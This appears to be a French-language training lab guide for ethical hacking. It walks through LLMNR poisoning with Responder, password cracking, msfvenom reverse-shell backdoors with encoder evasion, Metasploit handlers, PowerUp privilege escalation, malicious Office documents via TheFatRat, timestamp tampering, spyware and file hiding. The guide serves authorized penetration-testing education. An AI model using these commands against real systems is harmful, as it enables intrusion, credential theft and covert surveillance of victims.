Étant donné que la sécurité et la conformité sont des priorités élevées pour la plupart des organisations, les attaques contre les systèmes informatiques d'une organisation prennent de nombreuses formes différentes telles que l'usurpation d'identité, le schtroumpf et d'autres types d'attaques par déni de service (DoS). Ces attaques sont conçues pour nuire ou interrompre l'utilisation des systèmes opérationnels.

Auparavant, vous avez rassemblé toutes les informations possibles sur la cible grâce à des techniques telles que l'empreinte, l'analyse, l'énumération et l'analyse des vulnérabilités. Lors de la première étape (empreinte) de l'évaluation de la sécurité et des tests d'intrusion de votre organisation, vous avez collecté des informations open source sur votre organisation. Dans la deuxième étape (analyse), vous avez collecté des informations sur les ports et services ouverts, les systèmes d'exploitation et les défaillances de configuration. Dans la troisième étape (énumération), vous avez collecté des informations sur les noms NetBIOS, les ressources réseau partagées, les détails de stratégie et de mot de passe, les utilisateurs et les groupes d'utilisateurs, les tables de routage et les paramètres d'audit et de service. Dans la quatrième étape (analyse des vulnérabilités), vous avez collecté des informations sur les vulnérabilités du réseau, les erreurs de configuration des applications et des services, les applications installées sur le système cible, les comptes avec des mots de passe faibles et les fichiers et dossiers avec des autorisations faibles.

Désormais, la prochaine étape pour un pirate éthique ou un testeur d'intrusion consiste à effectuer un piratage du système sur le système cible en utilisant toutes les informations collectées lors des phases précédentes. Le piratage du système est l'une des étapes les plus importantes qui est effectuée après l'acquisition d'informations grâce aux techniques ci-dessus. Ces informations peuvent être utilisées pour pirater le système cible en utilisant diverses techniques et stratégies de piratage.

Le piratage du système aide à identifier les vulnérabilités et les failles de sécurité dans le système cible et à prédire l'efficacité des mesures de sécurité supplémentaires pour renforcer et protéger les ressources et les systèmes d'information contre les attaques.

Les laboratoires de ce module vous fourniront une expérience en temps réel dans l'exploitation des vulnérabilités sous-jacentes dans les systèmes cibles à l'aide de diverses sources en ligne et de techniques et d'outils de piratage de système. Cependant, les activités de piratage du système peuvent être illégales en fonction des politiques de l'organisation et des lois en vigueur. En tant que pirate éthique ou testeur de plumes, vous devez toujours acquérir une autorisation appropriée avant de procéder au piratage du système. 

**Présentation du piratage du système**

En préparation pour le piratage d'un système, vous devez suivre une certaine méthodologie. Vous devez d'abord obtenir des informations lors des phases d'empreinte, d'analyse, d'énumération et d'analyse de vulnérabilité, qui peuvent être utilisées pour exploiter le système cible.

Il y a quatre étapes dans le piratage du système :

    **Obtenir l'accès** : utilisez des techniques telles que le craquage des mots de passe et l'exploitation des vulnérabilités pour accéder au système cible

    **Escalade des privilèges** : exploitez les vulnérabilités connues existant dans les systèmes d'exploitation et les applications logicielles pour élever les privilèges

    **Maintenir l'accès** : Maintenir des niveaux d'accès élevés pour effectuer des activités malveillantes telles que l'exécution d'applications malveillantes et le vol, le masquage ou la falsification de fichiers système sensibles

    **Effacement des journaux** : évitez la reconnaissance par les utilisateurs légitimes du système et restez non détecté en effaçant les entrées correspondant aux activités malveillantes dans les journaux système, évitant ainsi la détection.

## Atelier 1 : Accéder au système
Présentation de l'obtention de l'accès

Les phases précédentes du piratage telles que l'empreinte et la reconnaissance, l'analyse, l'énumération et l'évaluation des vulnérabilités aident à identifier les failles de sécurité et les vulnérabilités qui existent dans les actifs informatiques organisationnels cibles. Vous pouvez utiliser ces informations pour accéder aux systèmes organisationnels cibles. Vous pouvez utiliser diverses techniques telles que le craquage de mots de passe et l'exploitation de vulnérabilités pour accéder au système cible. 
### Tâche 1 : effectuer une attaque en ligne active pour déchiffrer le mot de passe du système à l'aide de Responder 
LLMNR (Link Local Multicast Name Resolution) et NBT-NS (NetBIOS Name Service) sont deux éléments principaux des systèmes d'exploitation Windows qui sont utilisés pour effectuer la résolution de noms pour les hôtes présents sur le même lien. Ces services sont activés par défaut dans les systèmes d'exploitation Windows et peuvent être utilisés pour extraire les hachages de mot de passe d'un utilisateur.

Étant donné que la prise de conscience de cette attaque est faible, il y a de bonnes chances d'acquérir les informations d'identification de l'utilisateur lors d'un test de pénétration du réseau interne. En écoutant les demandes de diffusion LLMNR/NBT-NS, un attaquant peut usurper le serveur et envoyer une réponse prétendant être le serveur légitime. Une fois que le système victime a accepté la connexion, il est possible d'obtenir les informations d'identification de l'utilisateur de la victime en utilisant un outil tel que Responder.py.

Le répondeur est un empoisonneur LLMNR, NBT-NS et MDNS. Il répond aux requêtes NBT-NS (NetBIOS Name Service) spécifiques en fonction de leur suffixe de nom. Par défaut, l'outil répond uniquement à une demande de service de serveur de fichiers, qui est pour SMB.

Ici, nous utiliserons l'outil Responder pour extraire des informations telles que la version du système d'exploitation du système cible, la version du client, l'adresse IP du client NTLM et le hachage du nom d'utilisateur et du mot de passe NTLM. 
* type cd Responder and press Enter to navigate to the Responder tool folder.

* Type chmod +x ./Responder.py and press Enter to grant permissions to the script. 

* Type sudo ./Responder.py -I eth0 and press Enter.

* aller sur la machine cible et lancer ctrl+r et lancer le repertoire partager ctf-tools
![image](https://user-images.githubusercontent.com/66558590/170921749-c5d2830b-4e17-4727-8798-c583a24ed9ae.png)

* By default, Responder stores the logs in Home/Responder/logs. Navigate to the same location and double-click the SMB-NTLMv2-SSP-10.10.10.10.txt file.

* After completing the installation of John the Ripper, type sudo john /home/ubuntu/Responder/logs/[Log File Name.txt] and press Enter.
https://github.com/SpiderLabs/Responder

### Tâche 2 : Auditer les mots de passe du système à l'aide de L0phtCrack 
L0phtCrack est un outil conçu pour auditer les mots de passe et récupérer des applications. Il récupère les mots de passe Microsoft Windows perdus à l'aide d'un dictionnaire, d'un hybride, d'une table arc-en-ciel et d'attaques par force brute. Il peut également être utilisé pour vérifier la force d'un mot de passe.

Dans cet atelier, en tant que hacker éthique ou testeur d'intrusion, vous exécuterez l'outil L0phtCrack en fournissant à l'administrateur de la machine distante des identifiants d'utilisateur. Les mots de passe des comptes d'utilisateurs qui sont piratés en peu de temps sont faibles, ce qui signifie que vous devez prendre certaines mesures pour les renforcer.

Ici, nous allons auditer les mots de passe du système à l'aide de L0phtCrack. 
![image](https://user-images.githubusercontent.com/66558590/170922009-bd6ad7bd-4a9c-4b8a-967d-cd3dd2b5bd55.png)
![image](https://user-images.githubusercontent.com/66558590/170922034-ba64eb0b-649e-4d14-9721-1087ae1883e8.png)
![image](https://user-images.githubusercontent.com/66558590/170922056-3a334fb4-7129-4d75-9cee-4a30ec124e0e.png)
![image](https://user-images.githubusercontent.com/66558590/170922087-40fcb5c7-ad9e-4609-8557-f6534dc3d09e.png)
![image](https://user-images.githubusercontent.com/66558590/170922102-f7bfccf0-549b-41a3-899c-a0e88e4f4616.png)
![image](https://user-images.githubusercontent.com/66558590/170922121-841e7f8a-9b23-480d-b13e-c7e061248dde.png)
![image](https://user-images.githubusercontent.com/66558590/170922140-de4f2169-be47-4ca3-95a8-942e591e6040.png)
![image](https://user-images.githubusercontent.com/66558590/170922210-726c6a3d-ffbe-4fdb-9809-fb8a9babb8c4.png)
![image](https://user-images.githubusercontent.com/66558590/170922219-d853add3-9f6f-4511-8af0-671145256ead.png)
![image](https://user-images.githubusercontent.com/66558590/170922237-37ee08a7-4263-40b6-badc-09ea8fa5adcb.png)
![image](https://user-images.githubusercontent.com/66558590/170922252-df881745-76c8-41a3-ac59-a9680f48a975.png)
![image](https://user-images.githubusercontent.com/66558590/170922264-bb5318d8-a441-4759-9630-1c4735d84898.png)
![image](https://user-images.githubusercontent.com/66558590/170922285-6376871e-b566-4cff-b7b8-a46885349674.png)

https://l0phtcrack.gitlab.io/

### Tâche 3 : Rechercher les vulnérabilités sur les sites d'exploitation 
Les sites d'exploitation contiennent les détails des dernières vulnérabilités de divers systèmes d'exploitation, appareils et applications. Vous pouvez utiliser ces sites pour trouver des vulnérabilités pertinentes sur le système cible en fonction des informations recueillies, puis télécharger les exploits à partir de la base de données et utiliser des outils d'exploitation tels que Metasploit, pour obtenir un accès à distance.

Ici, nous essayons de trouver les vulnérabilités du système cible en utilisant divers sites d'exploitation tels que Exploit DB. 
https://www.exploit-db.com/ 

Vous pouvez également utiliser d'autres sites d'exploitation tels que VulDB (https://vuldb.com), MITRE CVE (https://cve.mitre.org), Vulners (https://vulners.com) et CIRCL CVE Search ( https://cve.circl.lu) pour trouver les vulnérabilités du système cible. 

### Tâche 4 : Exploiter les vulnérabilités côté client et établir une session VNC 

Les attaquants utilisent les vulnérabilités côté client pour accéder à la machine cible. VNC (Virtual Network Computing) permet à un attaquant d'accéder et de contrôler à distance les ordinateurs ciblés à l'aide d'un autre ordinateur ou appareil mobile depuis n'importe où dans le monde. Dans le même temps, VNC est également utilisé par les administrateurs réseau et les organisations de tous les secteurs industriels pour une gamme de scénarios et d'utilisations différents, y compris la fourniture d'un support informatique de bureau à des collègues et amis et l'accès aux systèmes et services en déplacement.

Cet atelier illustre la procédure d'exploitation appliquée sur une machine Windows 10 faiblement corrigée qui vous permet d'y accéder à distance via une connexion de bureau à distance.

Ici, nous verrons comment les attaquants peuvent exploiter les vulnérabilités des systèmes cibles pour établir des sessions VNC non autorisées à l'aide de Metasploit et contrôler à distance ces cibles. 

`msfvenom -p windows/meterpreter/reverse_tcp --platform windows -a x86 -f exe LHOST=[adresse IP de la machine hôte] LPORT=444 -o /root/Desktop/Test.exe`

`Type mkdir /var/www/html/share and press Enter to create a shared folder`

`Type chmod -R 755 /var/www/html/share and press Enter`

`Type chown -R www-data:www-data /var/www/html/share and press Enter`
`Copy the malicious file to the shared location by typing cp /root/Desktop/Test.exe /var/www/html/share and pressing Enter`

`type service apache2 start and press Enter.`

`Type msfconsole and press Enter`

`type use exploit/multi/handler and press Enter.`

`Type set payload windows/meterpreter/reverse_tcp and press Enter`

`Type set LHOST 10.10.10.13 and press Enter`

`Type set LPORT 444 and press Enter`

`type exploit and press Enter to start the listener.`
![image](https://user-images.githubusercontent.com/66558590/170922734-a23b9d9a-edc4-4e9c-a5f0-28f0124a8d2b.png)
![image](https://user-images.githubusercontent.com/66558590/170922757-098069f1-1c72-4eb9-8e88-523cdca87d6e.png)
https://github.com/PowerShellMafia/PowerSploit/blob/master/Privesc/PowerUp.ps1 
`Now, type upload /root/PowerSploit/Privesc/PowerUp.ps1 PowerUp.ps1 and press Enter. This command uploads the PowerSploit file (PowerUp.ps1) to the target system’s present working directory.`

PowerUp.ps1 is a program that enables a user to perform quick checks against a Windows machine for any privilege escalation opportunities. It utilizes various service abuse checks, .dll hijacking opportunities, registry checks, etc. to enumerate common elevation methods for a target system.

![image](https://user-images.githubusercontent.com/66558590/170922898-a5669286-50ff-4a1a-9d9c-f50f4e4ee5cd.png)
![image](https://user-images.githubusercontent.com/66558590/170922924-2868bacc-2317-480c-8a84-249c02aeff57.png)
`Type powershell -ExecutionPolicy Bypass -Command “. .\PowerUp.ps1;Invoke-AllChecks” and press Enter to run the PowerUp.ps1 file.`

![image](https://user-images.githubusercontent.com/66558590/170922976-3f334148-47cb-42e3-b1d7-a72fbe0b34a8.png)
`Now, type exit and press Enter to revert to the Meterpreter session.`

`Now, exploit VNC vulnerability to gain remote access to the Windows 10 machine. To do so, type run vnc and press Enter.`

![image](https://user-images.githubusercontent.com/66558590/170923070-92bea4dc-54ed-4fed-b6f8-0d3e4f6a91c9.png)

### Tâche 5 : Accéder à un système distant à l'aide d'Armitage

Armitage est un outil de collaboration d'équipe rouge scriptable pour Metasploit qui visualise les cibles, recommande des exploits et expose les fonctionnalités avancées de post-exploitation dans le cadre. À l'aide de cet outil, vous pouvez créer des sessions, partager des hôtes, capturer des données, télécharger des fichiers, communiquer via un journal des événements partagé et exécuter des bots pour automatiser les tâches de test d'intrusion.

Ici, nous utiliserons l'outil Armitage pour accéder à la machine cible distante. 
![image](https://user-images.githubusercontent.com/66558590/170923153-b3b135ae-2578-4a0c-a871-8ba78a00d1e5.png)
![image](https://user-images.githubusercontent.com/66558590/170923179-66ec40e9-ae9d-4cb1-b0cc-bd86f8cfe86b.png)
![image](https://user-images.githubusercontent.com/66558590/170923190-3bc1459a-ff87-4cd1-bcf4-29943525d24c.png)
![image](https://user-images.githubusercontent.com/66558590/170923236-7a91be18-1978-4bfb-bc12-b912371c8157.png)
![image](https://user-images.githubusercontent.com/66558590/170923249-f2272cf1-03a8-4032-a747-c5410da67d3e.png)
![image](https://user-images.githubusercontent.com/66558590/170923265-ae3cccea-cfb6-4b39-8538-adf34417f6d0.png)
![image](https://user-images.githubusercontent.com/66558590/170923281-d0fd5056-a240-49fb-a2b0-325c4e8b9fb7.png)
![image](https://user-images.githubusercontent.com/66558590/170923295-376395d9-0ace-4ac5-a27c-ccd4ccffb06d.png)
![image](https://user-images.githubusercontent.com/66558590/170923325-0d475a73-1b5d-4b96-9b08-afe91c462182.png)
![image](https://user-images.githubusercontent.com/66558590/170923338-59741591-f959-4b2e-afc9-fe2faa4954e4.png)
![image](https://user-images.githubusercontent.com/66558590/170923366-878e6c03-dc0b-4a55-8354-bacb6d3d4c9f.png)
![image](https://user-images.githubusercontent.com/66558590/170923387-34cf8ac6-8468-48db-af40-a3bd22c5a78e.png)
![image](https://user-images.githubusercontent.com/66558590/170923400-b7f89a08-1fb7-464f-8e1a-b7779bff83e6.png)
![image](https://user-images.githubusercontent.com/66558590/170923418-83878338-01b6-4638-8f85-104baf3957dd.png)
![image](https://user-images.githubusercontent.com/66558590/170923433-be255da2-2de4-40af-a1c1-7a1605745683.png)
![image](https://user-images.githubusercontent.com/66558590/170923453-4a098a3b-3c10-46fd-a65b-268660a63a14.png)
![image](https://user-images.githubusercontent.com/66558590/170923472-e8084e26-4692-4e3b-918b-e996e5cc861d.png)

### Tâche 6 : pirater une machine Windows avec un document Office malveillant à l'aide de TheFatRat 
L'ingénierie sociale est l'une des attaques les plus utilisées par les pirates. Comme le suggèrent les tendances récentes, de nombreuses grandes organisations sont victimes de ce vecteur d'attaque. Les attaquants incitent un employé d'un lieu de travail à cliquer sur des liens dans un document d'apparence légitime, qui s'avère malveillant et peut même échapper aux programmes antivirus.

TheFatRat est un outil d'exploitation qui compile les logiciels malveillants avec une charge utile populaire qui peut ensuite être exécutée sur les systèmes d'exploitation Windows, Android et Mac. Le logiciel offre un moyen simple de créer des portes dérobées et des charges utiles qui peuvent contourner la plupart des antivirus.

Ici, nous allons utiliser TheFatRat pour pirater la machine Windows avec un document bureautique malveillant. 
https://github.com/screetsec/TheFatRat
![image](https://user-images.githubusercontent.com/66558590/170923579-ad83d6e6-bdee-4f65-8f17-601f53b756af.png)
![image](https://user-images.githubusercontent.com/66558590/170923597-305feba9-b0b5-4d24-ad82-7646f1b2bdc8.png)
![image](https://user-images.githubusercontent.com/66558590/170923629-6b68fab4-3932-474e-905b-6bf9aa0255a2.png)
![image](https://user-images.githubusercontent.com/66558590/170923657-f4d04311-7d6f-46be-8dfd-5adc6b735b02.png)
![image](https://user-images.githubusercontent.com/66558590/170923676-3e752607-d8c4-4448-b20c-ca47253e1027.png)
![image](https://user-images.githubusercontent.com/66558590/170923701-e901912d-5ee7-4210-9b93-3d67cac7348e.png)
![image](https://user-images.githubusercontent.com/66558590/170923741-8b721b26-7f02-4cdf-9e20-de7a5fc9faec.png)
![image](https://user-images.githubusercontent.com/66558590/170923763-624fb4ba-3abc-46af-a59f-e23221dfc7a5.png)
![image](https://user-images.githubusercontent.com/66558590/170923779-c97a8698-3672-4936-a314-02695f0f8f5d.png)
![image](https://user-images.githubusercontent.com/66558590/170923794-3c5df069-d8d8-4d2c-b9b1-853da18ba221.png)
![image](https://user-images.githubusercontent.com/66558590/170923841-c80cdab2-b3a1-4604-b45d-5d47908119a2.png)
![image](https://user-images.githubusercontent.com/66558590/170923875-43e18bc9-148e-4ab8-ba27-4214cc166e70.png)
![image](https://user-images.githubusercontent.com/66558590/170923935-6c6a4428-dc15-49b5-b84e-05fd3f522589.png)
![image](https://user-images.githubusercontent.com/66558590/170923970-a3885d7a-8d86-4753-b9ae-81578da30337.png)
![image](https://user-images.githubusercontent.com/66558590/170924002-7f959775-bfec-4633-9f42-3804f5937e18.png)
![image](https://user-images.githubusercontent.com/66558590/170924050-63012ed4-8077-4882-9229-0f107440a74c.png)
`Type cp /root/Fatrat_Generated/BadDoc.docm /var/www/html/share`

`In the Terminal window, launch Metasploit by typing msfconsole and pressing Enter. `

![image](https://user-images.githubusercontent.com/66558590/170924226-f84540bf-289c-4070-a489-adb1b21d5d51.png)
![image](https://user-images.githubusercontent.com/66558590/170924251-8a0729e0-cbcf-427b-b73a-718b9c82c228.png)
![image](https://user-images.githubusercontent.com/66558590/170924287-f3ce8885-28a5-4e02-8a8c-e0f6bf8f5b63.png)

### Tâche 7 : effectuer une attaque par débordement de la mémoire tampon pour accéder à un système distant

Un tampon est une zone d'emplacements de mémoire adjacents alloués à un programme ou à une application pour gérer ses données d'exécution. Le débordement ou le dépassement de mémoire tampon est une vulnérabilité courante dans les applications ou les programmes qui acceptent plus de données que la mémoire tampon allouée. Cette vulnérabilité permet à l'application de dépasser la mémoire tampon lors de l'écriture de données dans la mémoire tampon et d'écraser les emplacements de mémoire voisins. De plus, cette vulnérabilité entraîne un comportement erratique du système, un plantage du système, des erreurs d'accès à la mémoire, etc. Les attaquants exploitent une vulnérabilité de débordement de la mémoire tampon pour injecter du code malveillant dans la mémoire tampon afin d'endommager les fichiers, de modifier les données du programme, d'accéder aux informations critiques, d'élever les privilèges, d'obtenir un accès au shell. , etc.

Cette tâche illustre la procédure d'exploitation appliquée à un serveur vulnérable s'exécutant sur le système de la victime. Ce serveur vulnérable est attaché à Immunity Debugger. En tant qu'attaquant, nous exploiterons ce serveur en utilisant un script malveillant pour obtenir un accès à distance au système de la victime. 

https://www.immunityinc.com/products/debugger/
## Atelier 2 : Effectuez une escalade de privilèges pour obtenir des privilèges plus élevés 

En tant que pirate éthique professionnel ou testeur d'intrusion, la deuxième étape du piratage du système consiste à augmenter les privilèges en utilisant les mots de passe des comptes d'utilisateurs obtenus lors de la première étape du piratage du système. Dans l'élévation des privilèges, vous tenterez d'obtenir un accès système au système cible, puis tenterez d'obtenir des privilèges de niveau supérieur au sein de ce système. Au cours de cette étape, vous utiliserez diverses techniques d'escalade de privilèges telles que l'emprunt d'identité de canal nommé, l'exploitation de services mal configurés, le pivotement et le relais pour obtenir des privilèges plus élevés sur le système cible.

L'escalade de privilèges est le processus d'obtention de plus de privilèges que ceux initialement acquis. Ici, vous pouvez tirer parti des défauts de conception, des erreurs de programmation, des bogues et des oublis de configuration dans le système d'exploitation et l'application logicielle pour obtenir un accès administratif au réseau et à ses applications associées.

Les portes dérobées sont des fichiers malveillants qui contiennent des chevaux de Troie ou d'autres applications infectieuses qui peuvent soit arrêter l'état de fonctionnement actuel d'une machine cible, soit même en obtenir un contrôle partiel ou complet. Ici, vous devez créer de telles portes dérobées pour accéder à distance au système cible. Vous pouvez envoyer ces portes dérobées par e-mail, applications Web de partage de fichiers et lecteurs réseau partagés, entre autres méthodes, et inciter les utilisateurs à les exécuter. Une fois qu'un utilisateur exécute une telle application, vous pouvez accéder à sa machine affectée et effectuer des activités telles que l'enregistrement de frappe et l'extraction de données sensibles.

**Présentation de l'escalade des privilèges**

Les privilèges sont un rôle de sécurité attribué aux utilisateurs pour des programmes, fonctionnalités, systèmes d'exploitation, fonctions, fichiers ou codes spécifiques. Ils limitent l'accès par type d'utilisateur. L'élévation des privilèges est requise lorsque vous souhaitez accéder à des ressources système auxquelles vous n'êtes pas autorisé à accéder. Elle se déroule sous deux formes : escalade verticale des privilèges et escalade horizontale des privilèges.

    **Élévation horizontale des privilèges**  : un utilisateur non autorisé tente d'accéder aux ressources, fonctions et autres privilèges appartenant à un utilisateur autorisé disposant d'autorisations d'accès similaires

    **Élévation verticale des privilèges**  : un utilisateur non autorisé tente d'accéder aux ressources et aux fonctions d'un utilisateur disposant de privilèges plus élevés, tel qu'un administrateur d'application ou de site.

### Tâche 1 : escalader les privilèges à l'aide des outils d'escalade de privilèges et exploiter les vulnérabilités côté client 
Les outils d'escalade de privilèges tels que BeRoot et linpostexp vous permettent d'exécuter une évaluation de configuration sur un système cible pour trouver des informations sur les vulnérabilités sous-jacentes des ressources système telles que les services, les autorisations de fichiers et de répertoires, la version du noyau et l'architecture. Grâce à ces informations, vous pouvez trouver un moyen d'exploiter davantage et d'élever les privilèges sur le système cible.

L'exploitation des vulnérabilités côté client vous permet d'exécuter une commande ou un binaire sur une machine cible pour obtenir des privilèges plus élevés ou contourner les mécanismes de sécurité. En utilisant ces exploits, vous pouvez en outre accéder aux comptes d'utilisateurs privilégiés et aux informations d'identification.

Cet atelier illustre la procédure d'exploitation sur une machine Windows 10 faiblement corrigée qui vous permet d'accéder via un shell Meterpreter, puis d'utiliser des techniques d'escalade de privilèges pour obtenir des privilèges administratifs sur la machine via le shell Meterpreter.

Ici, nous allons élever les privilèges en utilisant l'outil d'escalade de privilèges BeRoot et en exploitant davantage les vulnérabilités côté client. 

### Tâche 2 : pirater une machine Windows à l'aide de Metasploit et effectuer une post-exploitation à l'aide de Meterprete
Le Metasploit Framework est un outil permettant de développer et d'exécuter du code d'exploitation sur une machine cible distante. Il s'agit d'une plate-forme de test d'intrusion modulaire basée sur Ruby qui vous permet d'écrire, de tester et d'exécuter du code d'exploitation. Il contient une suite d'outils que vous pouvez utiliser pour tester les vulnérabilités de sécurité, énumérer les réseaux, exécuter des attaques et échapper à la détection. Meterpreter est une charge utile d'attaque Metasploit qui fournit un shell interactif qui peut être utilisé pour explorer la machine cible et exécuter du code.

Ici, nous allons pirater la machine Windows à l'aide de Metasploit et poursuivre la post-exploitation à l'aide de Meterpreter. 

`Type the command msfvenom -p windows/meterpreter/reverse_tcp --platform windows -a x86 -e x86/shikata_ga_nai -b "\x00" LHOST=10.10.10.13 -f exe > Desktop/Backdoor.exe and press Enter.`

`Type cp /root/Desktop/Backdoor.exe /var/www/html/share/`

`To start the handler, type exploit -j -z and press Enter.`

`Type sessions -i 1`

_To view the mace attributes of secret.txt, type timestomp secret.txt -v and press Enter. This displays the created time, accessed time, modified time, and entry modified time, as shown in the screenshot._

_To change the MACE value, type timestomp secret.txt -m “02/11/2018 08:10:03” and press Enter. This command changes the Modified value of the secret.txt file._



## Atelier 3 : Maintenir l'accès à distance et masquer les activités malveillantes 

En tant que hacker éthique professionnel ou testeur d'intrusion, la prochaine étape après avoir obtenu l'accès et augmenté les privilèges sur le système cible consiste à maintenir l'accès pour une exploitation ultérieure sur le système cible.

Désormais, vous pouvez exécuter à distance des applications malveillantes telles que des enregistreurs de frappe, des logiciels espions, des portes dérobées et d'autres programmes malveillants pour maintenir l'accès au système cible. Vous pouvez masquer les programmes ou fichiers malveillants à l'aide de méthodes telles que les rootkits, la stéganographie et les flux de données NTFS pour conserver l'accès au système cible.

Le maintien de l'accès vous aidera à identifier les failles de sécurité dans le système cible et à surveiller les activités informatiques des employés pour vérifier toute violation de la politique de sécurité de l'entreprise. Cela aidera également à prévoir l'efficacité des mesures de sécurité supplémentaires pour renforcer et protéger les ressources et les systèmes d'information contre les attaques. 

**Présentation de l'accès à distance et du masquage des activités malveillante**s

**Accès à distance**  : les techniques d'exécution de code à distance sont souvent exécutées après avoir initialement compromis un système et étendu l'accès aux systèmes distants présents sur le réseau cible.

Voici quelques-unes des techniques d'exécution de code à distance :

    Exploitation pour l'exécution du client
    Tâche planifiée
    Exécution des services
    Instrumentation de gestion Windows (WMI)
    Gestion à distance de Windows (WinRM)

**Masquage de fichier**s : Le masquage de fichiers est le processus de masquage des programmes malveillants à l'aide de méthodes telles que les rootkits, les flux NTFS et les techniques de stéganographie pour empêcher les programmes malveillants d'être détectés par des applications de protection telles que les applications antivirus, anti-malware et anti-spyware qui peuvent être installé sur le système cible. Cela aide à maintenir l'accès futur au système cible car un fichier malveillant caché fournit un accès direct au système cible sans le consentement de la victime.

### Tâche 1 : Surveillance et surveillance du système utilisateur à l'aide de Power Spy 
Aujourd'hui, les employés ont accès à un large éventail d'équipements de communication électronique. Le courrier électronique, la messagerie instantanée, les systèmes de positionnement global, les systèmes téléphoniques et les caméras vidéo ont donné aux employeurs de nouvelles façons de surveiller la conduite et les performances de leurs employés. De nombreux employés disposent d'un ordinateur portable et d'un téléphone mobile qu'ils peuvent emporter chez eux et utiliser pour leurs affaires en dehors du lieu de travail. La question de savoir si un employé peut raisonnablement s'attendre à ce qu'il respecte sa vie privée lorsqu'il utilise un tel équipement fourni par l'entreprise dépend, en grande partie, de la politique de sécurité que l'employeur a mise en place et communiquée aux employés.

La surveillance des employés permet aux organisations de surveiller les activités des employés et leur engagement dans les tâches liées au lieu de travail. Une organisation utilisant la surveillance des employés peut mesurer la productivité des employés et assurer la sécurité.

Les nouvelles technologies permettent aux employeurs de vérifier si les employés perdent du temps sur des sites Web récréatifs ou envoient des courriels non professionnels. Dans le même temps, les organisations doivent être conscientes des lois locales, afin que leurs intérêts commerciaux légitimes ne deviennent pas une invasion inacceptable de la vie privée des travailleurs. Avant de déployer un programme de surveillance des employés, vous devez clarifier les conditions d'utilisation acceptable et inacceptable des ressources de l'entreprise pendant les heures de travail et élaborer une politique d'utilisation acceptable (AUP) complète que le personnel doit accepter.

Power Spy est un logiciel de surveillance de l'activité informatique qui vous permet de connecter secrètement tous les utilisateurs sur un PC alors qu'ils ne le savent pas. Une fois le logiciel installé sur le PC, vous pouvez recevoir à distance des rapports de journal sur n'importe quel appareil via e-mail ou FTP. Vous pouvez consulter ces rapports dès que vous les recevez ou à tout moment opportun. Vous pouvez également vérifier directement les journaux à l'aide de la visionneuse de journaux sur le PC surveillé.

Ici, nous effectuerons la surveillance et la surveillance du système utilisateur à l'aide de Power Spy. 

### Tâche 2 : Surveillance et surveillance du système utilisateur à l'aide de Spytech SpyAgent
https://www.spytech-web.com/spyagent.shtml

Spytech SpyAgent est un puissant logiciel d'espionnage informatique qui vous permet de surveiller tout ce que les utilisateurs font sur un ordinateur, en mode furtif complet. SpyAgent fournit un large éventail de fonctionnalités de surveillance informatique essentielles, ainsi que le blocage de sites Web, d'applications et de clients de chat, la planification du verrouillage et la livraison à distance de journaux par e-mail ou FTP.

Ici, nous effectuerons la surveillance et la surveillance du système utilisateur à l'aide de Spytech SpyAgent. 

Vous pouvez également utiliser d'autres outils de logiciels espions tels que ACTIVTrak (https://activtrak.com), Veriato Cerebral (https://www.veriato.com), NetVizor (https://www.netvizor.net) et SoftActivity Monitor (https://www.softactivity.com) pour effectuer la surveillance et la surveillance du système sur le système cible. 

### Tâche 3 : Masquer les fichiers à l'aide de flux NTFS
Un hacker éthique professionnel ou un testeur d'intrusion doit comprendre comment cacher des fichiers à l'aide de flux NTFS (système de fichiers NT ou New Technology File System). NTFS est un système de fichiers qui stocke n'importe quel fichier à l'aide de deux flux de données, appelés flux de données NTFS, ainsi que des attributs de fichier. Le premier flux de données stocke le descripteur de sécurité pour le fichier à stocker, tel que les autorisations ; le second stocke les données dans un fichier. Les flux de données alternatifs sont un autre type de flux de données nommé qui peut être présent dans chaque fichier.

Ici, nous allons utiliser des flux NTFS pour masquer un fichier malveillant sur le système cible. 

### Tâche 4 : Masquer les données à l'aide de la stéganographie des espaces blancs 
Un attaquant sait que de nombreux types de fichiers différents peuvent contenir toutes sortes d'informations cachées et que le suivi ou la recherche de ces fichiers peut être une tâche presque impossible. Par conséquent, ils utilisent des techniques sténographiques pour masquer les données. Cela leur permet de récupérer des messages depuis leur base d'origine et de renvoyer des mises à jour sans qu'aucune activité malveillante ne soit détectée.

Ces messages peuvent être placés à la vue de tous et les serveurs qui fournissent ces fichiers ne sauront jamais qu'ils contiennent un contenu suspect. Trouver ces messages, c'est comme trouver la proverbiale « aiguille » dans la botte de foin du World Wide Web.

La stéganographie est l'art et la science d'écrire des messages cachés de manière à ce que personne d'autre que le destinataire prévu ne connaisse l'existence du message. La stéganographie est classée en fonction du support de couverture utilisé pour masquer le fichier. Un hacker éthique professionnel ou un testeur d'intrusion doit avoir une bonne connaissance des différentes techniques de stéganographie.

La stéganographie des espaces blancs est utilisée pour masquer les messages dans le texte ASCII en ajoutant des espaces blancs à la fin des lignes. Étant donné que les espaces et les tabulations ne sont généralement pas visibles dans les visualiseurs de texte, le message est effectivement caché aux observateurs occasionnels. Si le cryptage intégré est utilisé, le message ne peut pas être lu même s'il est détecté. Pour effectuer la stéganographie des espaces blancs, divers outils de stéganographie tels que la neige sont utilisés. Snow est un programme qui masque les messages dans les fichiers texte en ajoutant des tabulations et des espaces à la fin des lignes, et qui extrait les messages cachés des fichiers qui les contiennent. L'utilisateur masque les données dans le fichier texte en ajoutant des séquences de sept espaces maximum, entrecoupées de tabulations.

Ici, nous allons masquer les données à l'aide de l'outil de stéganographie Whitespace Snow. 

### Tâche 5 : Stéganographie d'images avec OpenStego
https://www.openstego.com/
Les images sont des objets de couverture populaires utilisés pour la stéganographie. Dans la stéganographie d'images, l'utilisateur masque les informations dans des fichiers image de différents formats tels que .PNG, .JPG ou .BMP.

OpenStego est un outil de stéganographie d'images qui cache des données à l'intérieur des images. Il s'agit d'une application basée sur Java qui prend en charge le cryptage des données par mot de passe pour une couche de sécurité supplémentaire. Il utilise l'algorithme DES pour le chiffrement des données, en conjonction avec le hachage MD5 pour dériver la clé DES du mot de passe fourni.

Ici, nous allons montrer comment du texte peut être masqué dans une image à l'aide de l'outil OpenStego. 

Vous pouvez également utiliser d'autres outils de stéganographie d'image tels que QuickStego (http://quickcrypto.com), SSuite Picsel https://www.ssuitesoft.com), CryptaPix (https://www.briggsoft.com) et gifshuffle ( http://www.darkside.com.au) pour effectuer une stéganographie d'image sur le système cible. 

### Tâche 6 : Canaux cachés à l'aide de Covert_TCP

